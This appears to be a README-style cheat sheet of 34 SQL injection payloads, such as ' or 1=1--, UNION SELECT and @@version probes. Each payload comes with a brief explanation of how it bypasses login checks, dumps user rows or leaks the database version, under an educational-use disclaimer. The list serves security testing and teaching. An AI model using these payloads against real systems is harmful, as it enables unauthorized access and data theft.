# SQL-Injection-Payloads
These are special strings that attackers can insert into vulnerable input fields (like login forms, search bars, or URL parameters) to manipulate the SQL query executed by the backend database.
# ⚠ Disclaimer — For Educational Purposes Only
The following information is provided strictly for ethical security research and educational purposes.
Do NOT use these SQL injection payloads on any system or network without explicit written permission from the owner.
Unauthorized testing, exploitation, or data access is illegal and may result in criminal charges, civil liability, and permanent damage to systems.
Always conduct testing in isolated, authorized environments such as your own lab or systems you are hired to test.

The author(s) take no responsibility for any misuse or damages resulting from the use of this information.

# SQL Injection Payloads Explained
Note: In all examples, imagine there’s a vulnerable SQL query like:
If input is not sanitized, attackers can inject SQL commands that change the query logic.
```
SELECT * FROM users WHERE username = '<input>' AND password = '<input>';
```
## 1. " or "a"="a

Meaning: Always true because "a"="a".

Effect: If inserted into a string field, it bypasses authentication.

## 2. " or "x"="x

Same as above, but uses "x"="x".

Purpose: Test if arbitrary string comparisons succeed.

## 3. " or 0=0 #

Meaning: 0=0 is always true; # comments out rest of the SQL line (MySQL style).

Effect: The password check gets ignored.

## 4. " or 0=0 --

Same as above but -- is the comment syntax for SQL Server/PostgreSQL.

-- ignores the rest of the line.

## 5. " or 1=1 or ""="

Meaning: Two true conditions: 1=1 and ""="".

Purpose: Ensure true condition in multiple ways.

## 6. " or 1=1--

The classic universal bypass.

Effect: Returns all rows because condition is always true.

## 7. "' or 1 --'"

Variant with mismatched quotes for different injection points.

Effect: Closes a string, makes 1 truthy, comments out rest.

## 8. ") or ("a"="a

Used in cases where input is injected inside parentheses.

Effect: Breaks out of original logic and inserts always-true condition.

## 9. '

Single quote alone is often used just to test for errors.

Purpose: Check if the app is vulnerable (syntax error reveals database type).

## 10. ' (select top 1

Meaning: Start a subquery to fetch first record (SQL Server).

Purpose: Data extraction if app outputs query results.

## 11. ' --

Meaning: End current string, comment out rest.

Purpose: Quickly bypass rest of query.

## 12. ' ;

Ends current SQL statement; can allow stacked queries if DB supports it.

Dangerous if combined with DROP TABLE, INSERT, etc.

## 13. ' UNION ALL SELECT

Meaning: Combine attacker-controlled query with existing result set.

Purpose: Extract other table data.

## 14. ' UNION SELECT

Same as above, but no ALL.

Used for: Enumerating DB structure.

## 15. ' or ''='

Meaning: Empty string equals empty string — always true.

## 16. ' or '1'='1

Classic boolean always-true check.

## 17. ' or '1'='1'--

Always true, then comment out rest.

## 18. ' or 'x'='x

Same as '1'='1 but with 'x'='x.

## 19. ' or (EXISTS)

Meaning: TRUE if a certain subquery returns rows.

Purpose: Enumeration of DB tables.

## 20. ' or 0=0 #

Same as earlier 0=0 with MySQL comment.

## 21. ' or 0=0 --

Same with SQL Server/PostgreSQL comment.

## 22. ' or 1 in (@@version)--

Meaning: Checks if 1 exists in a set containing DB version (SQL Server syntax).

Purpose: Leak DB version.

## 23. ' or 1=1 or ''='

Combines always-true conditions.

## 24. ' or 1=1--

Bypass login check.

## 25. ' or a=a--

Another always-true check.

## 26. ' or uid like '%

Meaning: Match any UID (wildcard %).

Purpose: Dump all users.

## 27. ' or uname like '%

Same as above but with username.

## 28. ' or user like '%'

Variant for DB user column.

## 29. ' or userid like '%'

Variant for userid field.

## 30. ' or username like '%'

Variant for username field.

## 31. 0 or 1=1

Meaning: Always true — no quotes needed.

Used when numeric input is expected.

## 32. 1 or 1 in (@@version)--

Same as earlier, but numeric start.

Purpose: DB version detection.

## 33. 1 or 1=1--

Always true for numeric fields.

## 34. or 1=1--

Meaning: Works when preceding input closes naturally.

Injected at places where no quotes are used.

